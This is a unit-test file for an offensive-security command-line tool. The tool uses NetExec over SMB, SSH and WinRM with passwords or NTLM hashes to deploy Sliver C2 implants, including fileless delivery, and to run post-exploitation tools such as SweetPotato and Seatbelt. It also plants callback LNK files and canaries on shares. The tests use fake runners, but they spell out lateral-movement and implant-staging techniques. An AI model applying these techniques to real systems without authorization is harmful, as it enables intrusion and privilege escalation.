        args = parse_args(["ssh", "192.0.2.10", "-u", "root", "-p", "secret", "-M", "sliver", "execute"])
        self.assertEqual((args.protocol, args.target, args.action), ("ssh", "192.0.2.10", "execute"))
        help_args = parse_args(["-M", "sliver", "help"])
        self.assertIsNone(help_args.protocol)
        self.assertEqual(help_args.action, "help")

    def test_sliver_session_defaults_are_required_and_sixty_seconds(self):
        args = parse_args(["ssh", "192.0.2.10", "-u", "root", "-p", "secret"])
        self.assertEqual(args.session_wait, 60)
        self.assertTrue(args.require_session)

    def test_session_wait_checks_once_more_at_deadline(self):
        class BoundaryOps:
            checks = 0

            def session_present(self, _name):
                self.checks += 1
                return self.checks == 2

        with patch("killshot_cli.time.monotonic", side_effect=[10.0, 11.0]):
            self.assertTrue(KillshotCLI._wait_for_session(BoundaryOps(), "expected", 1))

    def test_smb_script_canary_generates_and_uploads_benign_http_probe(self):
        args = parse_args([
            "smb", "192.0.2.20", "-u", "operator", "-p", "secret", "-d", "lab.local",
            "-M", "smb-script-canary", "--set", "share=deploy",
            "--set", "url=http://192.0.2.10:8000/test.txt", "--set", "name=ks-test.sh",
        ])
        observed = {}

        class InspectingRunner(FakeRunner):
            def execute(self, protocol, target, username, password, extra=None, timeout=45, **kwargs):
                extra = list(extra or [])
                if "--put-file" not in extra:
                    return completed("SMB 192.0.2.20 445 FILES [+] lab\\operator Windows 11")
                local = Path(extra[extra.index("--put-file") + 1])
                observed["content"] = local.read_text()
                observed["remote"] = extra[extra.index("--put-file") + 2]
                return completed("SMB 192.0.2.20 445 FILES [+] uploaded")

        self.assertEqual(KillshotCLI(args, runner=InspectingRunner(), output=lambda _line: None).run(), 0)
        self.assertIn("curl", observed["content"])
        self.assertIn("http://192.0.2.10:8000/test.txt", observed["content"])
        self.assertNotIn("/dev/tcp", observed["content"])
        self.assertNotIn("nc ", observed["content"])
        self.assertEqual(observed["remote"], r"\ks-test.sh")

    def test_smb_callback_lnk_generates_and_uploads_one_shot_canary(self):
        args = parse_args([
            "smb", "10.0.1.4", "-u", "operator", "-p", "secret",
            "-M", "smb-callback-lnk", "execute", "--set", "share=linux-deploy",
            "--set", "name=callback-test", "--set", "callback=192.0.2.10", "--set", "port=4444",
        ])
        observed = {}

        class InspectingRunner(FakeRunner):
            def execute(self, protocol, target, username, password, extra=None, timeout=45, **kwargs):
                extra = list(extra or [])
                if "--put-file" not in extra:
                    return completed("SMB 10.0.1.4 445 FILES [+] lab\\operator:secret Windows 11")
                local = Path(extra[extra.index("--put-file") + 1])
                observed["extra"] = extra
                observed["exists"] = local.is_file()
                observed["size"] = local.stat().st_size
                return completed("SMB host 445 FILES [+] File uploaded successfully")

        self.assertEqual(KillshotCLI(args, runner=InspectingRunner(), output=lambda _line: None).run(), 0)
        self.assertTrue(observed["exists"])
        self.assertGreater(observed["size"], 0)
        self.assertIn("linux-deploy", observed["extra"])
        self.assertIn(r"\callback-test.lnk", observed["extra"])

    def test_smb_callback_lnk_supports_http_get_without_execution(self):
        args = parse_args([
            "smb", "10.0.1.4", "-u", "operator", "-p", "secret",
            "-M", "smb-callback-lnk", "execute", "--set", "share=linux-deploy",
            "--set", "name=http-test", "--set", "url=http://192.0.2.10:8000/test.txt",
        ])
        observed = {}

        class InspectingRunner(FakeRunner):
            def execute(self, protocol, target, username, password, extra=None, timeout=45, **kwargs):
                extra = list(extra or [])
                if "--put-file" not in extra:
                    return completed("SMB 10.0.1.4 445 FILES [+] lab\\operator:secret Windows 11")
                import pylnk3
                local = Path(extra[extra.index("--put-file") + 1])
                observed["arguments"] = pylnk3.parse(str(local)).arguments
                return completed("SMB host 445 FILES [+] File uploaded successfully")

        self.assertEqual(KillshotCLI(args, runner=InspectingRunner(), output=lambda _line: None).run(), 0)
        self.assertIn("Invoke-WebRequest", observed["arguments"])
        self.assertIn("http://192.0.2.10:8000/test.txt", observed["arguments"])
        self.assertNotIn("Invoke-Expression", observed["arguments"])
        self.assertNotIn("iex", observed["arguments"].lower())

    def test_canary_generation_creates_one_shot_tcp_callback_without_shell(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "tcp-canary.cmd"
            args = parse_args([
                "-M", "canary", "generate", "--output", str(path),
                "--set", "callback=192.0.2.10", "--set", "port=4444",
            ])
            self.assertEqual(KillshotCLI(args, output=lambda _line: None).run(), 0)
            content = path.read_text()
            self.assertIn("TcpClient", content)
            self.assertIn("192.0.2.10", content)
            self.assertIn("4444", content)
            self.assertIn("KILLSHOT_CANARY_", content)
            self.assertIn(".Close()", content)
            self.assertNotIn("cmd.exe", content)
            self.assertNotIn("Invoke-Expression", content)

    def test_canary_generation_contains_unique_marker(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "canary.cmd"
            args = parse_args(["-M", "canary", "generate", "--output", str(path)])
            output = []
            result = KillshotCLI(args, output=output.append).run()
            self.assertEqual(result, 0)
            self.assertIn("KILLSHOT_CANARY_", path.read_text())
            self.assertIn("whoami", path.read_text())

    def test_password_uses_private_temporary_file(self):
        observed = {}

        def fake_run(argv, **_kwargs):
            self.assertNotIn("highly-secret", argv)
            password_path = Path(argv[argv.index("-p") + 1])
            observed["path"] = password_path
            observed["secret"] = password_path.read_text().strip()
            return completed("SSH host 22 host [+] ok")

        NetExecRunner(fake_run).execute("ssh", "host", "user", "highly-secret")
        self.assertEqual(observed["secret"], "highly-secret")
        self.assertFalse(observed["path"].exists())

    def test_parser_accepts_smb_ntlm_hash(self):
        ntlm_hash = "a" * 32
        args = parse_args([
            "smb", "192.0.2.10", "-u", "administrator", "-H", ntlm_hash,
            "-M", "sliver",
        ])
        self.assertEqual(args.ntlm_hash, ntlm_hash)
        self.assertIsNone(args.action)

    def test_hash_uses_private_temporary_file(self):
        ntlm_hash = "b" * 32
        observed = {}

        def fake_run(argv, **_kwargs):
            self.assertNotIn(ntlm_hash, argv)
            self.assertNotIn("-p", argv)
            hash_path = Path(argv[argv.index("-H") + 1])
            observed["path"] = hash_path
            observed["hash"] = hash_path.read_text().strip()
            return completed("SMB host 445 host [+] ok")

        NetExecRunner(fake_run).execute("smb", "host", "user", "", ntlm_hash=ntlm_hash)
        self.assertEqual(observed["hash"], ntlm_hash)
        self.assertFalse(observed["path"].exists())

    def test_cli_forwards_and_redacts_ntlm_hash(self):
        ntlm_hash = "c" * 32

        class HashRunner(FakeRunner):
            def execute(self, *args, ntlm_hash="", **kwargs):
                self.ntlm_hash = ntlm_hash
                return super().execute(*args, **kwargs)

        args = parse_args([
            "smb", "192.0.2.10", "-u", "administrator", "-H", ntlm_hash,
        ])
        runner = HashRunner()
        cli = KillshotCLI(args, runner=runner)
        self.assertTrue(cli.authenticate().success)
        self.assertEqual(runner.ntlm_hash, ntlm_hash)
        self.assertNotIn(ntlm_hash, cli._clean(ntlm_hash))

    def test_hash_rejects_password_and_non_smb_protocols(self):
        ntlm_hash = "d" * 32
        invalid = [
            ["smb", "192.0.2.10", "-u", "administrator", "-H", ntlm_hash, "-p", "secret"],
            ["winrm", "192.0.2.10", "-u", "administrator", "-H", ntlm_hash],
        ]
        for argv in invalid:
            with self.subTest(protocol=argv[0]):
                with patch("killshot_cli.KillshotCLI") as orchestrator:
                    self.assertEqual(main(argv), 1)
                    orchestrator.assert_not_called()

    def test_password_can_be_read_from_standard_input(self):
        from io import StringIO

        with patch("sys.stdin", StringIO("stdin-secret\n")):
            with patch("killshot_cli.KillshotCLI") as orchestrator:
                orchestrator.return_value.run.return_value = 0
                result = main([
                    "ssh", "192.0.2.10", "-u", "root", "--password-stdin",
                ])
        self.assertEqual(result, 0)
        self.assertEqual(orchestrator.call_args.args[0].password, "stdin-secret")

    def test_zero_listener_port_is_rejected(self):
        with patch("killshot_cli.KillshotCLI") as orchestrator:
            result = main([
                "ssh", "192.0.2.10", "-u", "root", "-p", "secret", "--lport", "0",
            ])
        self.assertEqual(result, 1)
        orchestrator.assert_not_called()

    def test_ssh_key_file_is_forwarded_with_empty_passphrase_argument(self):
        observed = {}

        def fake_run(argv, **_kwargs):
            observed["argv"] = argv
            return completed("SSH host 22 host [+] ok")

        NetExecRunner(fake_run).execute(
            "ssh", "host", "user", "", key_file="/home/operator/.ssh/id_ed25519"
        )
        self.assertIn("--key-file", observed["argv"])
        self.assertIn("/home/operator/.ssh/id_ed25519", observed["argv"])
        self.assertIn("-p", observed["argv"])
        self.assertEqual(observed["argv"][observed["argv"].index("-p") + 1], "")

    def test_parser_accepts_ssh_key_file(self):
        args = parse_args([
            "ssh", "192.0.2.10", "-u", "root",
            "--key-file", "/home/operator/.ssh/id_ed25519",
            "-M", "inventory", "execute",
        ])
        self.assertEqual(args.key_file, "/home/operator/.ssh/id_ed25519")

    def test_auth_only_detects_windows_over_ssh(self):
        args = parse_args(["ssh", "192.0.2.10", "-u", "root", "-p", "secret"])
        output = []
        result = KillshotCLI(args, runner=FakeRunner("windows"), output=output.append).run()
        self.assertEqual(result, 0)
        self.assertIn("Windows 11", "\n".join(output))
        self.assertNotIn("secret", "\n".join(output))
        self.assertNotIn("SSH host 22", "\n".join(output))

    def test_netexec_transport_chatter_is_removed_but_tool_output_remains(self):
        raw = (
            "SSH 192.0.2.10 22 192.0.2.10 [*] SSH-2.0-OpenSSH_for_Windows\n"
            "SSH 192.0.2.10 22 192.0.2.10 [+] Executed command\n"
            "SSH 192.0.2.10 22 192.0.2.10 [+] Starting Pipe Server...\n"
            "SSH 192.0.2.10 22 192.0.2.10 [-] ConnectNamedPipe timeout.\n"
        )
        cleaned = KillshotCLI._netexec_payload(raw)
        self.assertNotIn("OpenSSH", cleaned)
        self.assertNotIn("Executed command", cleaned)
        self.assertIn("Starting Pipe Server", cleaned)
        self.assertIn("ConnectNamedPipe timeout", cleaned)

    def test_clixml_progress_is_removed_but_detached_pid_remains(self):
        raw = (
            "#< CLIXML\nDetached PID: 6784\n"
            '<Objs Version="1.1.0.1" xmlns="http://schemas.microsoft.com/powershell/2004/04">'
            '<Obj S="progress"><MS><PR N="Record"><AV>Preparing modules for first use.</AV>'
            "</PR></MS></Obj></Objs>"
        )
        cleaned = KillshotCLI._netexec_payload(raw)
        self.assertEqual(cleaned, "Detached PID: 6784")
        self.assertNotIn("CLIXML", cleaned)
        self.assertNotIn("Preparing modules", cleaned)

    def test_clixml_error_text_is_preserved(self):
        raw = (
            "#< CLIXML\n"
            '<Objs xmlns="http://schemas.microsoft.com/powershell/2004/04">'
            '<S S="Error">Access is denied._x000D__x000A_</S></Objs>'
        )
        self.assertEqual(KillshotCLI._netexec_payload(raw), "Access is denied.")

    def test_detached_output_is_normalized_and_returns(self):
        class DetachedRunner(FakeRunner):
            def execute(self, protocol, target, username, password, extra=None, timeout=45):
                return completed(
                    "SSH host 22 host [+] Detached PID: 6784\n"
                    "SSH host 22 host [+] #< CLIXML\n"
                    "SSH host 22 host [+] <Objs><Obj S=\"progress\" /></Objs>\n"
                )

        args = parse_args([
            "ssh", "192.0.2.10", "-u", "root", "-p", "secret", "--color", "never",
        ])
        output = []
        cli = KillshotCLI(args, runner=DetachedRunner(), output=output.append)
        cli._execute_netexec("encoded command", background=True)
        self.assertIn("SSH", output[0])
        self.assertIn("[+] Detached process started: PID 6784", output[0])

    def test_smb_command_execution_quietly_cycles_methods_until_success(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "Administrator", "-p", "secret", "--local-auth",
        ])

        class CyclingRunner(FakeRunner):
            def execute(self, protocol, target, username, password, extra=None, timeout=45, **kwargs):
                extra = list(extra or [])
                self.calls.append((protocol, target, username, password, extra))
                method = extra[extra.index("--exec-method") + 1]
                if method == "wmiexec":
                    return completed("SMB host 445 host [-] WMIEXEC: Dcom initialization failed\n")
                return completed("SMB host 445 host [+] Command executed\n")

        runner = CyclingRunner()
        cli = KillshotCLI(args, runner=runner, output=lambda _line: None)
        result = cli._netexec(["-x", "whoami"])
        methods = [call[4][call[4].index("--exec-method") + 1] for call in runner.calls]
        self.assertEqual(methods, ["wmiexec", "smbexec"])
        self.assertIn("[+] Command executed", result.stdout)

    def test_windows_staging_defaults_to_user_profile(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "operator", "-p", "secret",
        ])
        cli = KillshotCLI(args, runner=FakeRunner(), output=lambda _line: None)
        self.assertEqual(
            cli._windows_staging(), (r"\Users\operator", r"C:\Users\operator"),
        )

    def test_windows_staging_falls_back_to_windows_temp_when_profile_lookup_fails(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "Administrator", "-p", "secret", "--local-auth",
        ])

        class ProfileFailureRunner(FakeRunner):
            def execute(self, protocol, target, username, password, extra=None, timeout=45, **kwargs):
                extra = list(extra or [])
                self.calls.append((protocol, target, username, password, extra))
                return completed("SMB host 445 host [-] WMIEXEC: Dcom initialization failed\n")

        cli = KillshotCLI(args, runner=ProfileFailureRunner(), output=lambda _line: None)
        self.assertEqual(cli._windows_staging(), (r"\Windows\Temp", r"C:\Windows\Temp"))

    def test_sliver_staging_retries_windows_temp_when_user_profile_upload_fails(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "Administrator", "-p", "secret", "--local-auth",
            "-M", "sliver", "execute", "--lhost", "192.0.2.20",
        ])

        class StageFallbackCLI(KillshotCLI):
            def __init__(self, parsed_args, runner_path, payload_path):
                super().__init__(parsed_args, runner=FakeRunner(), output=lambda _line: None)
                self.runner_path = runner_path
                self.payload_path = payload_path
                self.uploads = []
                self.commands = []

            def _sliver_runner(self, platform):
                return self.runner_path

            def _windows_staging(self):
                return r"\Users\Administrator", r"C:\Users\Administrator"

            def _upload_netexec(self, local, remote):
                self.uploads.append(remote)
                if remote.startswith(r"\Users\Administrator"):
                    raise OpsError("upload failed")

            def _execute_netexec(self, command, **kwargs):
                self.commands.append(command)
                return ""

        with tempfile.TemporaryDirectory() as tmp:
            runner_path = Path(tmp) / "runner.exe"
            payload_path = Path(tmp) / "payload.enc"
            runner_path.write_bytes(b"runner")
            payload_path.write_bytes(b"payload")
            cli = StageFallbackCLI(args, runner_path, payload_path)
            cli._launch_sliver_memory(payload_path, "abc123", "killshot-test", "windows")

        self.assertTrue(any(path.startswith(r"\Windows\Temp") for path in cli.uploads))
        self.assertTrue(any(r"C:\Windows\Temp" in command for command in cli.commands))

    def test_windows_staging_honors_remote_directory_override(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "operator", "-p", "secret",
            "--remote-dir", r"D:\Killshot Stage",
        ])
        cli = KillshotCLI(args, runner=FakeRunner(), output=lambda _line: None)
        self.assertEqual(
            cli._windows_staging(), (r"\Killshot Stage", r"D:\Killshot Stage"),
        )

    def test_detached_launcher_avoids_slow_cim_cmdlet(self):
        command = KillshotCLI._detached_windows_launch(
            "runner.exe -self payload.enc", r"C:\Users\operator",
        )
        encoded = command.rsplit(" ", 1)[-1]
        script = base64.b64decode(encoded).decode("utf-16le")
        self.assertIn("[wmiclass]", script)
        self.assertNotIn("Invoke-CimMethod", script)
        self.assertIn("Start-Process", script)
        self.assertIn("access.*denied", script)
        self.assertIn("$d='C:\\Users\\operator'", script)
        self.assertIn("Create($c,$d,$null)", script)
        self.assertIn("exit 0", script)

    def test_sliver_execute_uploads_and_launches(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "root", "-p", "secret", "--local-auth",
            "-M", "sliver", "execute", "--lhost", "192.0.2.20",
        ])
        output = []
        runner = FakeRunner()
        result = KillshotCLI(args, runner=runner, ops_factory=FakeOps, output=output.append).run()
        self.assertEqual(result, 0)
        extras = [call[4] for call in runner.calls]
        uploads = [item for item in extras if "--put-file" in item]
        self.assertEqual(len(uploads), 2)
        self.assertTrue(any("-x" in item for item in extras))
        self.assertTrue(any(any("-EncodedCommand" in token for token in item) for item in extras))
        self.assertIn("Sliver session connected", "\n".join(output))

    def test_sliver_execute_reuses_live_session_without_upload(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "root", "-p", "secret", "--local-auth",
            "-M", "sliver", "execute", "--lhost", "192.0.2.20",
        ])
        output = []
        runner = FakeRunner()
        result = KillshotCLI(
            args, runner=runner, ops_factory=ExistingSessionOps, output=output.append,
        ).run()
        self.assertEqual(result, 0)
        self.assertFalse(any("--put-file" in call[4] for call in runner.calls))
        self.assertIn("session already connected", "\n".join(output))

    def test_standalone_sliver_profile_requires_no_remote_identity(self):
        args = parse_args([
            "-M", "sliver", "generate", "--lhost", "192.0.2.20", "--lport", "8888",
        ])
        profile = KillshotCLI(args, runner=FakeRunner(), output=lambda _line: None)._profile("windows")
        profile.validate()
        self.assertEqual(profile.host, "standalone")
        self.assertEqual(profile.username, "local")

    def test_sliver_generate_without_target_or_credentials_writes_current_directory(self):
        args = parse_args([
            "-M", "sliver", "generate", "--lhost", "192.0.2.20", "--lport", "8888",
        ])
        with tempfile.TemporaryDirectory() as tmp:
            runner = Path(tmp) / "source-runner.exe"
            runner.write_bytes(b"runner")
            work = Path(tmp) / "work"
            work.mkdir()
            with patch.object(Path, "cwd", return_value=work):
                with patch.object(KillshotCLI, "_sliver_runner", return_value=runner):
                    result = KillshotCLI(
                        args, runner=FakeRunner(), ops_factory=FakeOps, output=lambda _line: None,
                    ).run()
            self.assertEqual(result, 0)
            self.assertEqual((work / "implant.enc").read_bytes(), b"fake")
            self.assertEqual((work / "runner.exe").read_bytes(), b"runner")

    def test_sliver_generate_copies_artifacts_to_current_directory(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "root", "-p", "secret", "--local-auth",
            "-M", "sliver", "generate", "--lhost", "192.0.2.20",
        ])
        with tempfile.TemporaryDirectory() as tmp:
            runner = Path(tmp) / "source-runner.exe"
            runner.write_bytes(b"runner")
            work = Path(tmp) / "work"
            work.mkdir()
            with patch.object(Path, "cwd", return_value=work):
                with patch.object(KillshotCLI, "_sliver_runner", return_value=runner):
                    result = KillshotCLI(
                        args, runner=FakeRunner(), ops_factory=FakeOps, output=lambda _line: None,
                    ).run()
            self.assertEqual(result, 0)
            self.assertEqual((work / "implant.enc").read_bytes(), b"fake")
            self.assertEqual((work / "runner.exe").read_bytes(), b"runner")

    def test_sliver_generate_forces_fresh_payload(self):
        observed = {}

        class GenerateOps(FakeOps):
            def generate_or_reuse(self, *, force=False):
                observed["force"] = force
                return super().generate_or_reuse(force=force)

        args = parse_args([
            "smb", "192.0.2.10", "-u", "root", "-p", "secret", "--local-auth",
            "-M", "sliver", "generate", "--lhost", "192.0.2.20",
        ])
        result = KillshotCLI(
            args, runner=FakeRunner(), ops_factory=GenerateOps, output=lambda _line: None,
        ).run()
        self.assertEqual(result, 0)
        self.assertTrue(observed["force"])

    def test_ssh_session_wait_defaults_to_sixty_seconds_and_is_required(self):
        args = parse_args([
            "ssh", "192.0.2.10", "-u", "root", "-p", "secret",
            "-M", "sliver", "--lhost", "192.0.2.20",
        ])
        with patch.object(KillshotCLI, "_launch_ssh_inline"):
            with patch.object(KillshotCLI, "_wait_for_session", return_value=False) as wait:
                with self.assertRaisesRegex(OpsError, "was not observed within 60s"):
                    KillshotCLI(
                        args, runner=FakeRunner(), ops_factory=NeverSessionOps,
                        output=lambda _line: None,
                    ).run()
        self.assertEqual(wait.call_args.args[2], 60)

    def test_winrm_session_wait_defaults_to_sixty_seconds_and_is_required(self):
        args = parse_args([
            "winrm", "192.0.2.10", "-u", "root", "-p", "secret", "--local-auth",
            "-M", "sliver", "--lhost", "192.0.2.20",
        ])
        with patch.object(KillshotCLI, "_launch_winrm_inline"):
            with patch.object(KillshotCLI, "_wait_for_session", return_value=False) as wait:
                with self.assertRaisesRegex(OpsError, "was not observed within 60s"):
                    KillshotCLI(
                        args, runner=FakeRunner(), ops_factory=NeverSessionOps,
                        output=lambda _line: None,
                    ).run()
        self.assertEqual(wait.call_args.args[2], 60)

    def test_winrm_inline_sliver_downloads_without_file_copy(self):
        import re
        import urllib.request

        downloaded = []

        class FakeClient:
            def __init__(self, *_args, **_kwargs):
                pass

            def copy(self, *_args):
                raise AssertionError("fileless delivery must not copy a runner")

            def execute_ps(self, script, **_kwargs):
                match = re.search(r"http://127\.0\.0\.1:\d+/[a-f0-9]+\.enc", script)
                self.assert_url = match.group(0)
                with urllib.request.urlopen(self.assert_url, timeout=5) as response:
                    downloaded.append(response.read())
                return "", "", 0

        args = parse_args([
            "winrm", "192.0.2.10", "-u", "root", "-p", "secret", "--local-auth",
            "--lhost", "127.0.0.1",
        ])
        cli = KillshotCLI(args, runner=FakeRunner(), output=lambda _line: None)
        with tempfile.TemporaryDirectory() as tmp:
            payload = Path(tmp) / "sliver.enc"
            payload.write_bytes(b"encoded-sliver")
            with patch("pypsrp.client.Client", FakeClient):
                cli._launch_winrm_inline(payload, "a" * 64)
        self.assertEqual(downloaded, [b"encoded-sliver"])

    def test_sliver_async_detach_is_success_without_observation_error(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "root", "-p", "secret", "--local-auth",
            "-M", "sliver", "execute", "--lhost", "192.0.2.20",
            "--no-require-session", "--session-wait", "0",
        ])
        output = []
        result = KillshotCLI(
            args, runner=FakeRunner(), ops_factory=NeverSessionOps, output=output.append,
        ).run()
        self.assertEqual(result, 0)
        rendered = "\n".join(output)
        self.assertIn("payload detached successfully", rendered)
        self.assertNotIn("not observed", rendered)

    def test_ssh_sliver_defaults_to_native_execution(self):
        args = parse_args([
            "ssh", "192.0.2.10", "-u", "root", "-p", "secret",
            "-M", "sliver", "--lhost", "192.0.2.20",
        ])
        runner = FakeRunner()
        with patch.object(KillshotCLI, "_launch_ssh_native") as launch:
            result = KillshotCLI(
                args, runner=runner, ops_factory=FakeOps, output=lambda _line: None,
            ).run()
        self.assertEqual(result, 0)
        launch.assert_called_once()

    def test_ssh_tool_defaults_to_native_execution(self):
        args = parse_args([
            "ssh", "192.0.2.10", "-u", "root", "-p", "secret",
            "-M", "seatbelt", "--lhost", "192.0.2.20",
        ])
        runner = FakeRunner()
        with tempfile.TemporaryDirectory() as tmp:
            payload = Path(tmp) / "seatbelt.enc"
            payload.write_bytes(b"encoded")
            with patch.object(KillshotCLI, "_generate_tool", return_value=payload) as generate:
                with patch.object(
                    KillshotCLI, "_launch_ssh_tool_native", return_value="Seatbelt output"
                ) as launch:
                    result = KillshotCLI(args, runner=runner, output=lambda _line: None).run()
        self.assertEqual(result, 0)
        generate.assert_called_once_with("seatbelt", fileless=True)
        launch.assert_called_once()
        self.assertFalse(any("--put-file" in call[4] for call in runner.calls))

    def test_winrm_tool_uploads_only_runner_and_fetches_payload_over_http(self):
        import urllib.request

        copies = []

        class FakeClient:
            def __init__(self, *_args, **_kwargs):
                pass

            def copy(self, source, destination):
                copies.append((source, destination))

            def execute_ps(self, command, **_kwargs):
                if "echo %USERPROFILE%" in command:
                    return "C:\\Users\\operator\r\n", "", 0
                if " -remote http://" in command:
                    url = command.split(" -remote ", 1)[1].split(" -sha256 ", 1)[0]
                    with urllib.request.urlopen(url, timeout=5) as response:
                        self.payload = response.read()
                    return "Seatbelt output", "", 0
                return "", "", 0

        args = parse_args([
            "winrm", "192.0.2.10", "-u", "root", "-p", "secret", "--local-auth",
            "-M", "seatbelt", "--lhost", "127.0.0.1",
        ])
        cli = KillshotCLI(args, runner=FakeRunner(), output=lambda _line: None)
        with tempfile.TemporaryDirectory() as tmp:
            runner = Path(tmp) / "runner.exe"
            runner.write_bytes(b"runner")
            payload = Path(tmp) / "seatbelt.enc"
            payload.write_bytes(b"encoded")
            with patch.object(KillshotCLI, "_sliver_runner", return_value=runner):
                with patch("pypsrp.client.Client", FakeClient):
                    with patch.object(KillshotCLI, "_present_tool_output"):
                        cli._launch_tool(payload, "seatbelt", "windows")
        self.assertEqual(copies, [(str(runner), copies[0][1])])
        self.assertNotIn(str(payload), copies[0][0])

    def test_winrm_transient_failures_are_retried_with_a_bounded_backoff(self):
        from pypsrp.exceptions import WinRMError

        args = parse_args([
            "winrm", "192.0.2.10", "-u", "root", "-p", "secret", "--local-auth",
        ])
        output = []
        cli = KillshotCLI(args, output=output.append)
        attempts = 0

        def operation():
            nonlocal attempts
            attempts += 1
            if attempts < 3:
                raise WinRMError("Bad HTTP response returned from the server. Code: 400")
            return "ok"

        with patch("killshot_cli.time.sleep") as sleep:
            self.assertEqual(cli._winrm_retry(operation), "ok")
        self.assertEqual(attempts, 3)
        self.assertEqual([call.args[0] for call in sleep.call_args_list], [1, 2])
        self.assertEqual(len(output), 2)

    def test_winrm_nontransient_failure_is_not_retried(self):
        from pypsrp.exceptions import WinRMError

        args = parse_args([
            "winrm", "192.0.2.10", "-u", "root", "-p", "secret", "--local-auth",
        ])
        cli = KillshotCLI(args, output=lambda _line: None)
        attempts = 0

        def operation():
            nonlocal attempts
            attempts += 1
            raise WinRMError("Access is denied")

        with self.assertRaisesRegex(WinRMError, "Access is denied"):
            cli._winrm_retry(operation)
        self.assertEqual(attempts, 1)

    def test_winrm_execution_has_a_bounded_wait(self):
        import time

        class SlowClient:
            def __init__(self, *_args, **_kwargs):
                pass

            def execute_ps(self, _command, **_kwargs):
                time.sleep(0.1)
                return "", "", 0

        args = parse_args([
            "winrm", "192.0.2.10", "-u", "root", "-p", "secret", "--local-auth",
        ])
        cli = KillshotCLI(args)
        with patch("pypsrp.client.Client", SlowClient):
            with self.assertRaisesRegex(OpsError, "exceeded 0.01s"):
                cli._winrm_execute("hostname", timeout=0.01)

    def test_winrm_result_file_directory_and_delayed_fetch(self):
        import urllib.request

        commands = []
        fetches = []

        class FakeClient:
            def __init__(self, *_args, **_kwargs):
                pass

            def copy(self, *_args):
                pass

            def execute_ps(self, command, **_kwargs):
                commands.append(command)
                if "echo %USERPROFILE%" in command:
                    return "C:\\Users\\operator\r\n", "", 0
                if " -remote http://" in command:
                    url = command.split(" -remote ", 1)[1].split(" -sha256 ", 1)[0]
                    with urllib.request.urlopen(url, timeout=5) as response:
                        response.read()
                    return "Process created, enjoy!", "", 0
                return "", "", 0

            def fetch(self, _remote, local):
                fetches.append(local)
                if len(fetches) < 3:
                    raise FileNotFoundError("not ready")
                Path(local).write_text("nt authority\\system\n")

        args = parse_args([
            "winrm", "192.0.2.10", "-u", "root", "-p", "secret", "--local-auth",
            "-M", "sweetpotato", "--lhost", "127.0.0.1",
        ])
        cli = KillshotCLI(args, runner=FakeRunner(), output=lambda _line: None)
        with tempfile.TemporaryDirectory() as tmp:
            runner = Path(tmp) / "runner.exe"
            runner.write_bytes(b"runner")
            payload = Path(tmp) / "sweetpotato.enc"
            payload.write_bytes(b"encoded")
            with patch("killshot_cli.Path.home", return_value=Path(tmp)):
                with patch.object(KillshotCLI, "_sliver_runner", return_value=runner):
                    with patch("pypsrp.client.Client", FakeClient):
                        with patch.object(KillshotCLI, "_present_tool_output"):
                            with patch("killshot_cli.time.sleep"):
                                cli._launch_tool(payload, "sweetpotato", "windows")
        self.assertEqual(len(fetches), 3)
        self.assertTrue(any('mkdir "C:\\Users\\operator"' in item for item in commands))

    def test_smb_result_file_output_is_validated(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "root", "-p", "secret", "--local-auth",
            "-M", "sweetpotato",
        ])
        cli = KillshotCLI(args, runner=FakeRunner(), output=lambda _line: None)
        with tempfile.TemporaryDirectory() as tmp:
            runner = Path(tmp) / "runner.exe"
            runner.write_bytes(b"runner")
            payload = Path(tmp) / "sweetpotato.enc"
            payload.write_bytes(b"encoded")

            def execute(command, **_kwargs):
                return "Process created, enjoy!" if " -self -local " in command else ""

            def download(_remote, local, **_kwargs):
                Path(local).parent.mkdir(parents=True, exist_ok=True)
                Path(local).write_text("Child exit code: 1\n")

            with patch("killshot_cli.Path.home", return_value=Path(tmp)):
                with patch.object(KillshotCLI, "_sliver_runner", return_value=runner):
                    with patch.object(KillshotCLI, "_execute_netexec", side_effect=execute):
                        with patch.object(KillshotCLI, "_upload_netexec"):
                            with patch.object(KillshotCLI, "_download_netexec", side_effect=download):
                                with patch.object(KillshotCLI, "_present_tool_output"):
                                    with self.assertRaisesRegex(OpsError, "Child exit code"):
                                        cli._launch_tool(payload, "sweetpotato", "windows")

    def test_http_port_defaults_to_automatic_and_accepts_override(self):
        self.assertEqual(parse_args([]).http_port, 0)
        self.assertEqual(parse_args(["--http-port", "8080"]).http_port, 8080)

    def test_tool_output_is_saved_privately_only_when_requested(self):
        with tempfile.TemporaryDirectory() as tmp:
            result_dir = Path(tmp)
            result_path = result_dir / "seatbelt.txt"
            args = parse_args(["-M", "seatbelt", "generate", "-o", str(result_path)])
            output = []
            cli = KillshotCLI(args, output=output.append)
            text = "\n".join(f"line-{index}" for index in range(80))
            cli._present_tool_output("seatbelt", text, result_dir, result_path)
            self.assertEqual(result_path.stat().st_mode & 0o777, 0o600)
            self.assertEqual(result_path.read_text(encoding="utf-8"), text + "\n")
            self.assertEqual(output, [f"[+] Output written: {result_path}"])

    def test_long_output_with_few_lines_is_printed_in_full(self):
        args = parse_args(["-M", "seatbelt", "generate"])
        output = []
        cli = KillshotCLI(args, output=output.append)
        with tempfile.TemporaryDirectory() as tmp:
            result_path = Path(tmp) / "seatbelt.txt"
            text = "\n".join(f"unique-line-{index:02d}-" + "x" * 1000 for index in range(40))
            cli._present_tool_output("seatbelt", text, Path(tmp), result_path)
            rendered = output[0]
            self.assertEqual(rendered, text)
            for index in range(40):
                self.assertEqual(rendered.count(f"unique-line-{index:02d}-"), 1)
            self.assertFalse(result_path.exists())

    def test_windows_console_output_decodes_utf8_and_cp437(self):
        self.assertEqual(
            KillshotCLI._windows_console_text("caf\u00c3\u00a9"),
            "caf\u00e9",
        )
        self.assertEqual(KillshotCLI._windows_console_text("\u00cd"), "\u2550")

    def test_secret_module_variables_are_redacted(self):
        args = parse_args([
            "ssh", "192.0.2.10", "-u", "root", "-p", "account-secret",
            "-M", "runascs", "execute", "--set", "password=module-secret",
        ])
        cli = KillshotCLI(args)
